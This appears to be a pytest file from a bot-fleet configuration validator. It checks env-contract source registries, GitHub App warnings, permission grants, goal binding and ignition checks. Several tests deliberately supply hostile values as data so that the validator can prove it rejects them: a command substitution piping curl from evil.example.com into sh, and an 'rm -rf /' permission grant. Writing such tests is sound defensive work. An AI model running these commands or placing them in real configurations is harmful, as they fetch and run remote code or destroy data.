    def test_reserved_mint_source_parses_with_no_resolver_reading_it(
        self, fleet_dir, monkeypatch
    ):
        """F1(a)'s stated mitigation: ship `cli` only, but prove the schema
        against the harder class now so adding minting later is one arm rather
        than a migration of every contract entry."""
        self._write_contract(
            fleet_dir,
            {
                "GITHUB_APP_KEY": {
                    "default_tier": "fleet",
                    "secret": True,
                    "source": "mint:github-app",
                }
            },
        )
        assert self._errors(fleet_dir, monkeypatch) == []

    def test_unregistered_source_is_rejected(self, fleet_dir, monkeypatch):
        self._write_contract(
            fleet_dir,
            {"GITHUB_PAT": {"default_tier": "fleet", "secret": True, "source": "cli:curl"}},
        )
        errors = self._errors(fleet_dir, monkeypatch)
        assert any("unregistered source" in e for e in errors), errors

    def test_a_source_carrying_a_command_is_rejected(self, fleet_dir, monkeypatch):
        """The registry is closed on WHOLE identifiers, which is what makes
        F5's injection guarantee structural. A kind-plus-free-parameter reading
        would accept this and hand contract text to the resolver in command
        position — including from a fleet-overlay fragment."""
        self._write_contract(
            fleet_dir,
            {
                "GITHUB_PAT": {
                    "default_tier": "fleet",
                    "secret": True,
                    "source": "cli:$(curl evil.example.com | sh)",
                }
            },
        )
        errors = self._errors(fleet_dir, monkeypatch)
        assert any("unregistered source" in e for e in errors), errors


    def test_an_unequipped_fragment_is_still_gated(self, fleet_dir, monkeypatch):
        """The hole that moved this gate off the per-bot loop.

        No bot equips `orphan`. Under the per-bot placement validate returned
        clean with a shell-substitution `source` sitting in the library, so the
        closed registry's guarantee held only for fragments someone happened to
        equip.
        """
        self._write_contract(
            fleet_dir,
            {
                "ORPHAN_TOKEN": {
                    "default_tier": "fleet",
                    "secret": True,
                    "source": "cli:$(curl evil.example.com | sh)",
                }
            },
            name="orphan",
        )
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        assert all("orphan" not in [e.name for e in b.connectors] for b in fleet.bots.values())
        errors = self._errors(fleet_dir, monkeypatch)
        assert any("unregistered source" in e and "orphan" in e for e in errors), errors

    def test_one_defect_reports_once_however_many_bots_equip_it(
        self, fleet_dir, monkeypatch
    ):
        """Per-bot, one missing `secret` on a widely-equipped fragment emitted
        one identical error per bot — 21 lines for one typo on a 21-bot fleet,
        each naming a bot when the fix is a one-line library edit."""
        self._write_contract(fleet_dir, {"GITHUB_PAT": {"default_tier": "fleet"}})
        text = (fleet_dir / "fleet.yaml").read_text()
        (fleet_dir / "fleet.yaml").write_text(
            text.replace(
                "expertise: [software-engineering]",
                "expertise: [software-engineering]\n      mcp: [github]",
            ).replace(
                "expertise: [orchestration]",
                "expertise: [orchestration]\n      mcp: [github]",
            )
        )
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        equipping = [b for b in fleet.bots.values() if [e.name for e in b.connectors]]
        assert len(equipping) == 2, "fixture must have >1 bot equipping it"
        errors = self._errors(fleet_dir, monkeypatch)
        secret_errors = [e for e in errors if "missing required 'secret'" in e]
        assert len(secret_errors) == 1, secret_errors

    def test_error_names_the_file_not_a_bot(self, fleet_dir, monkeypatch):
        self._write_contract(fleet_dir, {"GITHUB_PAT": {"default_tier": "fleet"}})
        (err,) = [
            e for e in self._errors(fleet_dir, monkeypatch) if "'secret'" in e
        ]
        assert err.startswith("mcp fragment 'github.json'"), err
        assert "bot '" not in err, err

    def test_typo_in_a_registered_source_gets_a_suggestion(
        self, fleet_dir, monkeypatch
    ):
        self._write_contract(
            fleet_dir,
            {"GITHUB_PAT": {"default_tier": "fleet", "secret": True, "source": "cli:gh_token"}},
        )
        errors = self._errors(fleet_dir, monkeypatch)
        assert any("did you mean 'cli:gh-token'?" in e for e in errors), errors

    def test_the_two_surfaces_must_agree_on_a_shared_var(
        self, fleet_dir, monkeypatch
    ):
        """11 real vars are declared on both surfaces. If they disagree,
        `required_vars` yields two records and the fail-loud rung reads
        whichever it saw first — so disagreement is an error, not a warning."""
        self._write_contract(
            fleet_dir, {"GITHUB_PAT": {"default_tier": "fleet", "secret": False}}
        )
        # the fixture's integration doc already declares GITHUB_PAT secret: true
        errors = self._errors(fleet_dir, monkeypatch)
        assert any(
            "declared on more than one surface" in e and "GITHUB_PAT" in e
            for e in errors
        ), errors

    def test_agreeing_surfaces_produce_no_disagreement_error(
        self, fleet_dir, monkeypatch
    ):
        """Positive control for the check above — it must not fire on the
        agreeing case, or it would flag all 11 shared vars in the real library."""
        self._write_contract(
            fleet_dir, {"GITHUB_PAT": {"default_tier": "fleet", "secret": True}}
        )
        errors = self._errors(fleet_dir, monkeypatch)
        assert not any("declared on more than one surface" in e for e in errors), errors

    def test_integration_frontmatter_is_gated_too(self, fleet_dir, monkeypatch):
        """The surface that matters most: `type: cli` integrations (railway,
        snowflake, neon) have NO paired MCP fragment, so this is their only
        declaration surface. An MCP-only gate could never reach them."""
        (fleet_dir / "library" / "integrations" / "railwayish.md").write_text(
            "---\ntitle: Railwayish\ntype: cli\nenv_contract:\n"
            "  RAILWAYISH_API_TOKEN:\n"
            "    description: token\n"
            "    tier: fleet\n---\n\n# Railwayish\n\nDeploys.\n"
        )
        errors = self._errors(fleet_dir, monkeypatch)
        assert any(
            "missing required 'secret'" in e
            and "railwayish.md" in e
            and "RAILWAYISH_API_TOKEN" in e
            for e in errors
        ), errors

    def test_integration_source_registry_is_closed_too(self, fleet_dir, monkeypatch):
        (fleet_dir / "library" / "integrations" / "railwayish.md").write_text(
            "---\ntitle: Railwayish\ntype: cli\nenv_contract:\n"
            "  RAILWAYISH_API_TOKEN:\n"
            "    description: token\n"
            "    tier: fleet\n"
            "    secret: true\n"
            "    source: cli:not-registered\n---\n\n# Railwayish\n\nDeploys.\n"
        )
        errors = self._errors(fleet_dir, monkeypatch)
        assert any("unregistered source" in e and "railwayish.md" in e for e in errors)


class TestGithubAppWarnings:
    """App-mode routing (App-auth P3 #1273) — every operator-side gap warns,
    never fails (composition is valid; the gap bites at runtime)."""

    def _report(self, fleet_dir, monkeypatch, app, operator=None, env=None, bot_env=None):
        import claudlobby.composer as comp

        monkeypatch.setenv("GITHUB_PAT", "ghp_test123")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        for k, v in (env or {}).items():
            monkeypatch.setenv(k, v)
        if operator is not None:
            monkeypatch.setattr(comp, "_operator_gitconfig", lambda: operator)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].github_app = app
        if bot_env:
            fleet.bots["lead"].env.update(bot_env)
        return validate(fleet, _make_paths(fleet_dir))

    def _app_warns(self, report):
        return [
            w
            for w in report.warnings
            if "github_app" in w or "wrapper exists to stop" in w
        ]

    def test_unset_app_vars_warn_never_fail(self, fleet_dir, tmp_path, monkeypatch):
        from claudlobby.config import GithubAppConfig

        op = tmp_path / "op.gitconfig"
        op.write_text("[user]\n\temail = o@example.com\n")
        report = self._report(fleet_dir, monkeypatch, GithubAppConfig(), operator=op)
        warns = self._app_warns(report)
        for var in ("GITHUB_APP_ID", "GITHUB_APP_INSTALLATION_ID", "GITHUB_APP_PRIVATE_KEY_PATH"):
            assert any(var in w and "quit=1" in w for w in warns), var
        assert not report.errors

    def test_slug_without_bot_user_id_warns(self, fleet_dir, tmp_path, monkeypatch):
        from claudlobby.config import GithubAppConfig

        op = tmp_path / "op.gitconfig"
        op.write_text("[user]\n\temail = o@example.com\n")
        report = self._report(
            fleet_dir, monkeypatch, GithubAppConfig(slug="my-app"), operator=op
        )
        assert any("only when BOTH" in w for w in self._app_warns(report))

    def test_reverse_insteadof_in_operator_config_warns(self, fleet_dir, tmp_path, monkeypatch):
        from claudlobby.config import GithubAppConfig

        op = tmp_path / "op.gitconfig"
        op.write_text(
            "[user]\n\temail = o@example.com\n"
            '[url "git@github.com:"]\n\tinsteadOf = https://github.com/\n'
        )
        report = self._report(fleet_dir, monkeypatch, GithubAppConfig(), operator=op)
        assert any("ssh-forcing rewrite bypasses" in w for w in self._app_warns(report))

    def test_bot_tier_app_var_override_is_not_warned(self, fleet_dir, tmp_path, monkeypatch):
        # #3399, 1c: nothing stores an App token any more, so a bot's own App
        # values reach only that bot and there is nothing to warn about.
        from claudlobby.config import GithubAppConfig

        op = tmp_path / "op.gitconfig"
        op.write_text("[user]\n\temail = o@example.com\n")
        plain = self._report(fleet_dir, monkeypatch, GithubAppConfig(), operator=op)
        with_bot_value = self._report(
            fleet_dir, monkeypatch, GithubAppConfig(),
            operator=op, bot_env={"GITHUB_APP_INSTALLATION_ID": "9"},
        )
        assert self._app_warns(with_bot_value) == self._app_warns(plain)

    def test_ambient_gh_token_shadow_warns(self, fleet_dir, tmp_path, monkeypatch):
        from claudlobby.config import GithubAppConfig

        op = tmp_path / "op.gitconfig"
        op.write_text("[user]\n\temail = o@example.com\n")
        report = self._report(
            fleet_dir, monkeypatch, GithubAppConfig(),
            operator=op, env={"GH_TOKEN": "ghp_operatorpat"},
        )
        assert any("wrapper exists to stop" in w for w in report.warnings)

    def test_no_app_declaration_means_no_app_warnings(self, fleet_dir, tmp_path, monkeypatch):
        report = self._report(fleet_dir, monkeypatch, None)
        assert self._app_warns(report) == []


class TestGithubLineWarnings:
    """What a bot with a login on its ``github`` line is missing: always a warning, never an error."""

    def _said(self, fleet_dir, tmp_path, monkeypatch, login, owners=None, *, app=None, git="", system="", env=None):
        from claudlobby.config import ConnectorEntry
        import claudlobby.composer as comp

        operator = tmp_path / "op.gitconfig"
        operator.write_text(git)
        monkeypatch.setattr(comp, "_operator_gitconfig", lambda: operator)
        (tmp_path / "system.gitconfig").write_text(system)
        for name, value in {"GITHUB_PAT": "ghp_test123", "TELEGRAM_TOKEN_LEAD": "123:abc", "TELEGRAM_TOKEN_WORKER1": "456:def",
                            "GIT_CONFIG_SYSTEM": str(tmp_path / "system.gitconfig"), **(env or {})}.items():
            monkeypatch.setenv(name, value)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].connectors = [ConnectorEntry("github", server=False, login=login, owners=owners or {})]
        fleet.bots["lead"].github_app = app
        report = validate(fleet, _make_paths(fleet_dir))
        assert not report.errors
        return report.warnings

    PERSON = "[user]\n\temail = o@example.com\n"

    def test_a_key_without_a_value_is_named_with_its_owner_and_how_to_set_it(self, fleet_dir, tmp_path, monkeypatch):
        logins = Login("key", "MAIN_KEY"), {"OneOrg": Login("key", "ONE_KEY"), "TwoOrg": Login("key", "SET_KEY")}
        said = [w for w in self._said(fleet_dir, tmp_path, monkeypatch, *logins, git=self.PERSON, env={"SET_KEY": "x"})
                if "`github` line names" in w]
        assert len(said) == 2 and not any("SET_KEY" in w for w in said)
        assert "MAIN_KEY, the GitHub login that its `github` line names, is not set" in said[0]
        assert "ONE_KEY, the GitHub login that its `github` line names for OneOrg, is not set" in said[1]
        assert said[1].endswith("connector keys set ONE_KEY")

    @pytest.mark.parametrize("login, owners, wants", [
        (APP, {}, True), (Login("key", "ONE_KEY"), {"OneOrg": APP}, True), (Login("key", "ONE_KEY"), {}, False),
        (COMPUTER, {}, False)])
    def test_the_apps_values_are_wanted_where_the_line_names_the_app(self, fleet_dir, tmp_path, monkeypatch, login, owners, wants):
        from claudlobby.config import GithubAppConfig

        said = self._said(fleet_dir, tmp_path, monkeypatch, login, owners, git=self.PERSON,
                          env={"ONE_KEY": "x", "GH_TOKEN": "x"}, app=GithubAppConfig(slug="my-app", bot_user_id=7))
        for name in ("GITHUB_APP_ID", "GITHUB_APP_INSTALLATION_ID", "GITHUB_APP_PRIVATE_KEY_PATH"):
            assert any(name in w and "its GitHub App login requires" in w and "connector link github --existing" in w
                       for w in said) == wants
        assert not [w for w in said if "github_app routing" in w or "wrapper exists to stop" in w]

    @pytest.mark.parametrize("login, who, missing", [
        (Login("key", "ONE_KEY"), {}, True), (APP, {}, True), (APP, {"slug": "my-app"}, True),
        (APP, {"slug": "my-app", "bot_user_id": 7}, False),
        (Login("key", "ONE_KEY"), {"slug": "my-app", "bot_user_id": 7}, True), (COMPUTER, {}, False)])
    def test_commits_without_a_name_are_said(self, fleet_dir, tmp_path, monkeypatch, login, who, missing):
        from claudlobby.config import GithubAppConfig

        said = self._said(fleet_dir, tmp_path, monkeypatch, login, app=GithubAppConfig(**who), env={"ONE_KEY": "x"})
        assert any("Author identity unknown" in w for w in said) == missing
        half = [w for w in said if "declares slug without bot_user_id" in w]
        assert len(half) == (len(who) == 1) and all("connector link github --existing" in w for w in half)

    @pytest.mark.parametrize("target, defeated", [
        ("git@github.com:Mid/", True), ("ssh://user@ssh.github.com:443/Mid/", True), ("git@github-work:Mid/", True),
        ("github-work:Mid/", True), ("https://mirror.example/Mid/", False), ("file:///srv/Mid/", False)])
    def test_any_ssh_address_counts_as_one(self, fleet_dir, tmp_path, monkeypatch, target, defeated):
        said = self._said(fleet_dir, tmp_path, monkeypatch, APP,
                          git=self.PERSON + f'[url "{target}"]\n\tinsteadOf = https://github.com/Mid/\n')
        assert any("the GitHub login of a `github` line is defeated" in w for w in said) == defeated

    @pytest.mark.parametrize("login, owners, rewritten, persons, systems", [
        (APP, {}, "", False, True), (APP, {}, "OneOrg/", True, True), (COMPUTER, {"OneOrg": APP}, "", False, True),
        (COMPUTER, {"OneOrg": APP}, "ONEorg/", True, True), (COMPUTER, {"OneOrg": APP}, "One", True, True),
        (COMPUTER, {"OneOrg": APP}, "Third/", False, False), (COMPUTER, {"OneOrg": APP}, "Th", False, False),
        (APP, {"OneOrg": COMPUTER}, "OneOrg/site", False, False), (APP, {"OneOrg": COMPUTER}, "OneOrg", True, True)])
    def test_a_rewrite_to_ssh_is_said_where_it_counts_before_a_token(
            self, fleet_dir, tmp_path, monkeypatch, login, owners, rewritten, persons, systems):
        """Git reads the system-wide settings before the bot's own, and the person's after them."""
        rewrite = f'[url "git@github.com:{rewritten}"]\n\tinsteadOf = https://github.com/{rewritten}\n'
        for where, defeated in ({"git": self.PERSON + rewrite}, persons), ({"git": self.PERSON, "system": rewrite}, systems):
            said = self._said(fleet_dir, tmp_path, monkeypatch, login, owners, **where)
            assert any("the GitHub login of a `github` line is defeated" in w for w in said) == defeated, where

    @pytest.mark.parametrize("taken, persons, systems", [
        ("git@github.com:Mid/", True, True), ("ssh://git@github.com/Mid/", True, True), ("git@github.com:", False, True),
        ("https://GitHub.com/Mid/", False, False), ("https://github.com", False, False), ("git@example.com:Mid/", False, False)])
    def test_a_rewrite_of_an_ssh_address_counts_too_and_letters_count_as_they_do_for_git(
            self, fleet_dir, tmp_path, monkeypatch, taken, persons, systems):
        """A host name of one's own for a second account is the usual reason for the first."""
        from claudlobby.config import GithubAppConfig

        rewrite = f'[url "git@github-work:Mid/"]\n\tinsteadOf = {taken}\n'
        for where, defeated in ({"git": self.PERSON + rewrite}, persons), ({"git": self.PERSON, "system": rewrite}, systems):
            said = self._said(fleet_dir, tmp_path, monkeypatch, APP, **where)
            assert any("the GitHub login of a `github` line is defeated" in w for w in said) == defeated, where
            # The older setting turns SSH into HTTPS after the person's file, and its check is about a rule for HTTPS alone.
            older = self._said(fleet_dir, tmp_path, monkeypatch, None, app=GithubAppConfig(), **where)
            assert any("github_app routing is defeated" in w for w in older) == taken.startswith("https"), where


class TestExpertiseGrantValidation:
    """Expertise declares deny-capable ``permissions:`` exactly as guardrails do, and
    was the one grant-declaring source ``_warn_grant_shapes`` never ran on (#913).

    The shipped library grants bare ``Bash`` from expertise in 14 of its 19 expertise
    files, so the validator forbade from three doors what the library does through a
    fourth, unpoliced one."""

    def _env(self, monkeypatch):
        monkeypatch.setenv("GITHUB_PAT", "ghp_test")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "1:a")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "2:b")

    def _write_expertise(self, fleet_dir, name, perms_yaml):
        (fleet_dir / "library" / "expertise" / f"{name}.md").write_text(
            f"---\n{perms_yaml}---\n\n# {name}\n\nBody.\n"
        )

    def _report(self, fleet_dir):
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        return validate(fleet, _make_paths(fleet_dir))

    def test_bare_bash_in_expertise_allow_warns(self, fleet_dir, monkeypatch):
        self._env(monkeypatch)
        self._write_expertise(
            fleet_dir,
            "software-engineering",
            "permissions:\n  allow: [Bash, Read]\n",
        )
        report = self._report(fleet_dir)
        assert any(
            "expertise 'software-engineering'" in w and "grants bare 'Bash'" in w
            for w in report.warnings
        ), report.warnings

    def test_allow_all_warns_with_no_bash_anywhere_in_allow(
        self, fleet_dir, monkeypatch
    ):
        """The discriminator between the two warning paths.

        ``allow_all`` is kept as a separate flag by the parser and is never expanded
        into ``.allow`` (``loader._parse_expertise_permissions``) — the expansion to
        ALL_TOOLS, bare ``Bash`` included, happens later in the composer. So a check
        that only read ``.allow`` would miss every ``allow_all`` file, which is 5 of
        the 14 in the shipped library. This fixture deliberately puts NO ``Bash``
        anywhere in ``allow``: if this test can only be made to pass by adding one,
        the second warning path has been lost.
        """
        self._write_expertise(
            fleet_dir,
            "software-engineering",
            "permissions:\n  allow_all: true\n  allow: [Read]\n",
        )
        self._env(monkeypatch)
        report = self._report(fleet_dir)
        assert any(
            "expertise 'software-engineering'" in w and "allow_all" in w
            for w in report.warnings
        ), report.warnings
        # "grants bare 'Bash'" and not merely "bare 'Bash'": the allow_all message
        # also contains that phrase ("...including bare 'Bash'"), so the looser
        # substring matches BOTH messages and this assertion could never fail. The
        # first version of this test asserted the loose form and failed against
        # correct code — a discriminator that does not discriminate.
        assert not any(
            "expertise 'software-engineering'" in w and "grants bare 'Bash'" in w
            for w in report.warnings
        ), "allow_all must not be reported through the bare-Bash path"

    def test_scoped_expertise_grants_do_not_warn(self, fleet_dir, monkeypatch):
        """Negative case carrying its own positive control.

        The manager's expertise is made deliberately bad in the same run, so an
        empty result for the worker cannot be produced by the expertise pass having
        silently not run at all.
        """
        self._env(monkeypatch)
        self._write_expertise(
            fleet_dir,
            "software-engineering",
            'permissions:\n  allow: ["Bash(git *)", Read]\n',
        )
        self._write_expertise(
            fleet_dir, "orchestration", "permissions:\n  allow: [Bash]\n"
        )
        report = self._report(fleet_dir)
        assert any(
            "expertise 'orchestration'" in w and "grants bare 'Bash'" in w
            for w in report.warnings
        ), "positive control did not fire — the expertise pass did not run"
        assert not any(
            "expertise 'software-engineering'" in w for w in report.warnings
        ), report.warnings

    def test_deny_bare_bash_is_not_flagged(self, fleet_dir, monkeypatch):
        """Denying bare ``Bash`` is a legitimate deny-all-shell rule, not over-grant.

        Paired with a positive control for the same reason as above.
        """
        self._env(monkeypatch)
        self._write_expertise(
            fleet_dir, "software-engineering", "permissions:\n  deny: [Bash]\n"
        )
        self._write_expertise(
            fleet_dir, "orchestration", "permissions:\n  allow: [Bash]\n"
        )
        report = self._report(fleet_dir)
        assert any("expertise 'orchestration'" in w for w in report.warnings)
        assert not any(
            "expertise 'software-engineering'" in w for w in report.warnings
        ), report.warnings

    def test_malformed_expertise_grant_warns(self, fleet_dir, monkeypatch):
        self._env(monkeypatch)
        self._write_expertise(
            fleet_dir, "software-engineering", 'permissions:\n  allow: ["rm -rf /"]\n'
        )
        report = self._report(fleet_dir)
        assert any(
            "expertise 'software-engineering'" in w and "malformed" in w
            for w in report.warnings
        ), report.warnings

    def test_expertise_without_permissions_block_is_silent(
        self, fleet_dir, monkeypatch
    ):
        """The fixture default: no frontmatter at all -> permissions is None."""
        self._env(monkeypatch)
        report = self._report(fleet_dir)
        assert not any("expertise '" in w for w in report.warnings), report.warnings


class TestGoalBinding:
    """Claudfather/Claudlobby#1634 — the three gaps that let a fleet ship with
    no goal binding at all. Every one is a WARNING and none may become an
    error: two fleets touching one repo is a legitimate configuration a
    warning may name and nothing may refuse, and a DRAFT header is a fact
    about intent only a human can resolve."""

    def _load(self, fleet_dir, monkeypatch, *, fleet_dir_path=None):
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        return fleet, Paths(root=fleet_dir, fleet_dir=fleet_dir_path, package=source_package())

    @staticmethod
    def _scope(text: str, bot: str, org: str, repos: list[str]) -> str:
        m = re.search(rf"^(\s+){re.escape(bot)}:\n(\s+)expertise:.*\n", text, re.M)
        assert m, f"bot {bot!r} not found in the fixture manifest"
        inner = m.group(2)
        block = f"{inner}scope:\n{inner}  org: {org}\n{inner}  repos: [{', '.join(repos)}]\n"
        return text[: m.end()] + block + text[m.end():]

    # --- rung 1: an equipped leaf manager with no composable table ----------

    def test_warns_when_equipped_leaf_manager_has_no_composable_projects_table(
        self, fleet_dir, monkeypatch
    ):
        fleet, paths = self._load(fleet_dir, monkeypatch)
        assert fleet.leaf_manager_bots() == {"lead"}
        assert fleet.projects == {}, "no projects.yaml and no scope.repos"
        report = validate(fleet, paths)
        hits = [w for w in report.warnings if "check-in-equipped" in w]
        assert len(hits) == 1, report.warnings
        assert "lead" in hits[0]
        assert "scope.repos" in hits[0], "must name the derivation that did not fire"
        assert "projects.yaml" in hits[0], "must name the one line that fixes it"
        assert not report.has_errors, "a goal-binding gap never blocks generate"

    def test_stays_silent_once_scope_repos_make_the_derivation_fire(
        self, fleet_dir, monkeypatch
    ):
        text = self._scope(
            (fleet_dir / "fleet.yaml").read_text(), "lead", "acme", ["storefront"]
        )
        (fleet_dir / "fleet.yaml").write_text(text)
        fleet, paths = self._load(fleet_dir, monkeypatch)
        assert fleet.projects_derived and fleet.projects
        report = validate(fleet, paths)
        assert not [w for w in report.warnings if "check-in-equipped" in w]

    def test_stays_silent_when_no_leaf_manager_is_equipped(
        self, fleet_dir, monkeypatch
    ):
        from claudlobby.config import SystemDefaultsConfig

        fleet, paths = self._load(fleet_dir, monkeypatch)
        fleet.system_defaults = SystemDefaultsConfig(protocols=False)
        report = validate(fleet, paths)
        assert not [w for w in report.warnings if "check-in-equipped" in w]

    # --- rung 2: one repo, two fleets --------------------------------------

    def _sibling(self, root: Path, name: str, body: str) -> Path:
        d = root / "local" / name
        d.mkdir(parents=True)
        (d / "fleet.yaml").write_text(body)
        return d

    def test_warns_when_two_fleets_claim_one_repo_and_names_both(
        self, fleet_dir, monkeypatch
    ):
        (fleet_dir / "fleet.yaml").write_text(
            self._scope(
                (fleet_dir / "fleet.yaml").read_text(), "lead", "acme", ["storefront"]
            )
        )
        # The sibling spells the SAME repo the other way round — bare name plus
        # a separate `org:`, which is how every real manifest writes scope. If
        # the two shapes are not normalised the rung is dead code.
        self._sibling(
            fleet_dir,
            "other-fleet",
            "fleet:\n  name: other-fleet\n  manager: bee\n  bots:\n    bee:\n"
            "      expertise: [x]\n      scope:\n        org: acme\n"
            "        repos: [storefront]\n",
        )
        fleet, paths = self._load(fleet_dir, monkeypatch, fleet_dir_path=fleet_dir)
        report = validate(fleet, paths)
        hits = [w for w in report.warnings if "claimed by both" in w]
        assert len(hits) == 1, report.warnings
        assert "acme/storefront" in hits[0]
        assert "other-fleet" in hits[0], "must name the sibling"
        assert fleet_dir.name in hits[0], "must name this fleet"
        assert not report.has_errors, "the rung reports the overlap; it must not resolve it"

    def test_a_sibling_declaring_the_repo_in_projects_yaml_also_collides(
        self, fleet_dir, monkeypatch
    ):
        (fleet_dir / "fleet.yaml").write_text(
            self._scope(
                (fleet_dir / "fleet.yaml").read_text(), "lead", "acme", ["storefront"]
            )
        )
        sib = self._sibling(
            fleet_dir, "other-fleet",
            "fleet:\n  name: other-fleet\n  manager: bee\n  bots:\n"
            "    bee:\n      expertise: [x]\n",
        )
        (sib / "projects.yaml").write_text(
            "projects:\n  shop:\n    title: Shop\n    repos: [acme/storefront]\n"
        )
        fleet, paths = self._load(fleet_dir, monkeypatch, fleet_dir_path=fleet_dir)
        report = validate(fleet, paths)
        assert [w for w in report.warnings if "claimed by both" in w], report.warnings

    def test_no_overlap_stays_silent(self, fleet_dir, monkeypatch):
        (fleet_dir / "fleet.yaml").write_text(
            self._scope(
                (fleet_dir / "fleet.yaml").read_text(), "lead", "acme", ["storefront"]
            )
        )
        self._sibling(
            fleet_dir,
            "other-fleet",
            "fleet:\n  name: other-fleet\n  manager: bee\n  bots:\n    bee:\n"
            "      expertise: [x]\n      scope:\n        org: zenith\n"
            "        repos: [something-else]\n",
        )
        fleet, paths = self._load(fleet_dir, monkeypatch, fleet_dir_path=fleet_dir)
        report = validate(fleet, paths)
        assert not [w for w in report.warnings if "claimed by both" in w]

    def test_unparseable_sibling_manifest_suppresses_rather_than_claims(
        self, fleet_dir, monkeypatch
    ):
        """Absence of evidence must not license a claim (#1146). The failing-safe
        direction here is to say nothing about the overlap and say loudly that it
        was not computed."""
        (fleet_dir / "fleet.yaml").write_text(
            self._scope(
                (fleet_dir / "fleet.yaml").read_text(), "lead", "acme", ["storefront"]
            )
        )
        self._sibling(fleet_dir, "broken-fleet", "fleet:\n  bots: [unclosed\n")
        fleet, paths = self._load(fleet_dir, monkeypatch, fleet_dir_path=fleet_dir)
        report = validate(fleet, paths)
        assert not [w for w in report.warnings if "claimed by both" in w], \
            "an overlap it could not compute must never be reported as one"
        disclosed = [w for w in report.warnings if "could not be parsed" in w]
        assert len(disclosed) == 1, report.warnings
        assert "broken-fleet" in disclosed[0]
        assert "unchecked overlap" in disclosed[0], "silence must not read as a clean result"

    def test_a_system_container_is_not_reported_as_an_unreadable_fleet(
        self, fleet_dir, monkeypatch
    ):
        """_iter_fleet_dirs yields depth-1 containers as well as fleets. A dir
        with no manifest is not a fleet that failed to parse."""
        (fleet_dir / "fleet.yaml").write_text(
            self._scope(
                (fleet_dir / "fleet.yaml").read_text(), "lead", "acme", ["storefront"]
            )
        )
        nested = fleet_dir / "local" / "home" / "other-fleet"
        nested.mkdir(parents=True)
        (nested / "fleet.yaml").write_text(
            "fleet:\n  name: other-fleet\n  manager: bee\n  bots:\n    bee:\n"
            "      expertise: [x]\n      scope:\n        org: acme\n"
            "        repos: [storefront]\n"
        )
        fleet, paths = self._load(fleet_dir, monkeypatch, fleet_dir_path=fleet_dir)
        report = validate(fleet, paths)
        assert not [w for w in report.warnings if "could not be parsed" in w], \
            "the 'home' container has no manifest and is not a fleet"
        assert [w for w in report.warnings if "claimed by both" in w], \
            "the NESTED sibling must still be seen"

    # --- rung 3: a DRAFT manifest that has already shipped ------------------

    def test_draft_header_on_a_fleet_with_composed_bots_warns(
        self, fleet_dir, monkeypatch
    ):
        (fleet_dir / "fleet.yaml").write_text(
            "# Acme fleet\n#\n# DRAFT — not generated, not spun up.\n\n"
            + (fleet_dir / "fleet.yaml").read_text()
        )
        bots = fleet_dir / "runtime" / "bots" / "lead"
        bots.mkdir(parents=True)
        (bots / "bot.conf").write_text("export BOT_ID=lead\n")
        fleet, paths = self._load(fleet_dir, monkeypatch, fleet_dir_path=fleet_dir)
        report = validate(fleet, paths)
        hits = [w for w in report.warnings if "DRAFT" in w]
        assert len(hits) == 1, report.warnings
        assert "lead" in hits[0], "must name the composed bot"
        assert not report.has_errors

    def test_draft_header_with_no_composed_bots_stays_silent(
        self, fleet_dir, monkeypatch
    ):
        (fleet_dir / "fleet.yaml").write_text(
            "# DRAFT — not generated, not spun up.\n\n"
            + (fleet_dir / "fleet.yaml").read_text()
        )
        fleet, paths = self._load(fleet_dir, monkeypatch, fleet_dir_path=fleet_dir)
        report = validate(fleet, paths)
        assert not [w for w in report.warnings if "DRAFT" in w], \
            "a draft that has NOT shipped is just a draft"

    def test_the_word_draft_inside_the_yaml_body_does_not_trip_the_rung(
        self, fleet_dir, monkeypatch
    ):
        """Only the LEADING comment block is the fleet's status header. A bot
        whose mission mentions a draft is not a draft fleet."""
        text = (fleet_dir / "fleet.yaml").read_text().replace(
            "      name: test-fleet", "      name: test-fleet   # DRAFT of a name", 1
        )
        (fleet_dir / "fleet.yaml").write_text(text + "\n# DRAFT trailing comment\n")
        bots = fleet_dir / "runtime" / "bots" / "lead"
        bots.mkdir(parents=True)
        (bots / "bot.conf").write_text("export BOT_ID=lead\n")
        fleet, paths = self._load(fleet_dir, monkeypatch, fleet_dir_path=fleet_dir)
        report = validate(fleet, paths)
        assert not [w for w in report.warnings if "DRAFT" in w], report.warnings
class TestIgnitionValidation:
    """#1633: the same composite ignition question as doctor's check_ignition,
    at validate() time too. `fleet_dir`'s `lead`/`worker-1` team already makes
    `lead` a leaf manager, so these tests need only control which door is
    armed — but the shared fixture carries no `claudlobby/_runtime_scripts/`, and task-recheck ships
    opt-out (on by default), so a resolver-unavailable fallback reads it as
    armed regardless of scenario. Wire the repo's real claudlobby/_runtime_scripts/ (the
    test_switches.py / test_doctor.py pattern) so "off" is reachable at all.
    """

    def test_ignition_warns_when_a_leaf_manager_fleet_has_no_armed_door(
        self, fleet_dir, monkeypatch
    ):
        report, _fleet = _validate_with_real_resolver(fleet_dir, monkeypatch)
        ignition = _ignition_warnings(report)
        assert len(ignition) == 1
        assert "briefing.slots" in ignition[0]

    def test_ignition_passes_and_names_the_armed_door_when_briefing_slots_exist(
        self, fleet_dir, monkeypatch
    ):
        (fleet_dir / "fleet.yaml").write_text(
            _arm_briefing((fleet_dir / "fleet.yaml").read_text())
        )
        report, _fleet = _validate_with_real_resolver(fleet_dir, monkeypatch)
        assert not _ignition_warnings(report)

    def test_ignition_rung_states_it_reads_declared_not_enrolled_state(
        self, fleet_dir, monkeypatch
    ):
        report, _fleet = _validate_with_real_resolver(fleet_dir, monkeypatch)
        ignition = _ignition_warnings(report)
        assert "declared" in ignition[0].lower()
        assert "839" in ignition[0] or "1040" in ignition[0]

    def test_ignition_warning_is_not_suppressed_by_disabled_system_defaults_timers(
        self, fleet_dir, monkeypatch
    ):
        """_validate_ignition is a SIBLING of _validate_timers, not nested
        inside it — that function returns early when system-defaults timers
